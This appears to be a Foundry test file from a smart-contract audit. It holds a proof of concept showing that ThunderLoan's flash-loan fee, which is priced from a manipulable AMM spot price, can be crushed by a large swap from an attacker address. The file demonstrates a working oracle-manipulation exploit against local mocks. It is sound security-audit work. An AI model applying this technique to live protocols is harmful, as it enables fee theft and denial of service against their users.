// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { Test } from "forge-std/Test.sol";
import { ThunderLoan } from "../../src/protocol/ThunderLoan.sol";
import { ThunderLoanUpgraded } from "../../src/upgradedProtocol/ThunderLoanUpgraded.sol";
import { ERC20Mock } from "@openzeppelin/contracts/mocks/ERC20Mock.sol";
import { MockConstantProductPool } from "../mocks/MockConstantProductPool.sol";
import { MockPoolFactoryReal } from "../mocks/MockPoolFactoryReal.sol";
import { ERC1967Proxy } from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";

/// @title PoC: H1 - Oracle spot price manipulation zeroes/skews the flash-loan fee
/// @notice getCalculatedFee uses a live AMM spot price (getPriceOfOnePoolTokenInWeth), which is
///         manipulable within the same tx by swapping the pool's reserves. An attacker can:
///         (a) drive the fee to 0 (fee == 0 -> updateExchangeRate reverts -> flash loan DoS), or
///         (b) drive it arbitrarily low to take large flash loans for ~nothing.
contract PocOracleFeeManipulation is Test {
    ThunderLoanUpgraded public tlV2Impl;
    MockPoolFactoryReal public factory;
    ERC1967Proxy public proxy;
    ThunderLoanUpgraded public thunderLoan;
    ERC20Mock public weth;
    ERC20Mock public tokenA;
    MockConstantProductPool public pool;

    address owner = makeAddr("owner");
    address lp = makeAddr("lp");
    address attacker = makeAddr("attacker");

    // price = 1 tokenA == 1000 weth; pool seeded 200k tokenA / 200e6 weth
    uint256 constant SEED_TOKEN = 200_000e18;
    uint256 constant SEED_WETH = 200_000_000e18;

    function setUp() public {
        vm.prank(owner);
        tlV2Impl = new ThunderLoanUpgraded();

        factory = new MockPoolFactoryReal();
        weth = new ERC20Mock();
        tokenA = new ERC20Mock();

        // Seed a constant-product pool: tokenA : weth = 1:1000 per token
        pool = new MockConstantProductPool(tokenA, weth, SEED_TOKEN, SEED_WETH);
        tokenA.mint(address(pool), SEED_TOKEN);
        weth.mint(address(pool), SEED_WETH);

        factory.createPoolFor(address(tokenA), pool);

        proxy = new ERC1967Proxy(address(tlV2Impl), "");
        thunderLoan = ThunderLoanUpgraded(address(proxy));
        thunderLoan.initialize(address(factory));

        // LP supplies liquidity to ThunderLoan (owner whitelists token first)
        vm.prank(address(this));
        thunderLoan.setAllowedToken(tokenA, true);
        vm.startPrank(lp);
        tokenA.mint(lp, 10_000e18);
        tokenA.approve(address(thunderLoan), type(uint256).max);
        thunderLoan.deposit(tokenA, 10_000e18);
        vm.stopPrank();
    }

    function test_PoC_OracleManipulation_ZeroFee() public {
        // Baseline honest fee for a 1000 tokenA flash loan
        uint256 honestFee = thunderLoan.getCalculatedFee(tokenA, 1000e18);
        assertGt(honestFee, 0, "honest fee should be >0");

        // Attacker: flash-swaps ~200M tokenA INTO the pool to crush its weth price (~1000x).
        tokenA.mint(attacker, 200_000_000e18);
        vm.startPrank(attacker);
        tokenA.approve(address(pool), type(uint256).max);
        pool.swapTokenForWeth(200_000_000e18);
        vm.stopPrank();

        // Post-manipulation fee
        uint256 manipulatedFee = thunderLoan.getCalculatedFee(tokenA, 1000e18);

        // Fee driven down by >1000x
        assertLt(manipulatedFee, honestFee / 1000, "fee collapsed by >1000x");
    }

    function test_PoC_FeeZeroForSmallAmounts_CheapToken() public {
        // Honest fee for a 1-tokenA borrow: 0.3% of its weth price (3 wei @ 1000 weth/token)
        uint256 honestFeeSmall = thunderLoan.getCalculatedFee(tokenA, 1e18);
        // Crush the price -> fee for the same small borrow collapses by many orders of magnitude
        tokenA.mint(attacker, 200_000_000e18);
        vm.startPrank(attacker);
        tokenA.approve(address(pool), type(uint256).max);
        pool.swapTokenForWeth(200_000_000e18);
        uint256 crushedFee = thunderLoan.getCalculatedFee(tokenA, 1e18); // borrow 1 tokenA
        vm.stopPrank();
        assertLt(crushedFee, honestFeeSmall / 1e5, "fee collapsed by >1e5 on small borrow");
    }
}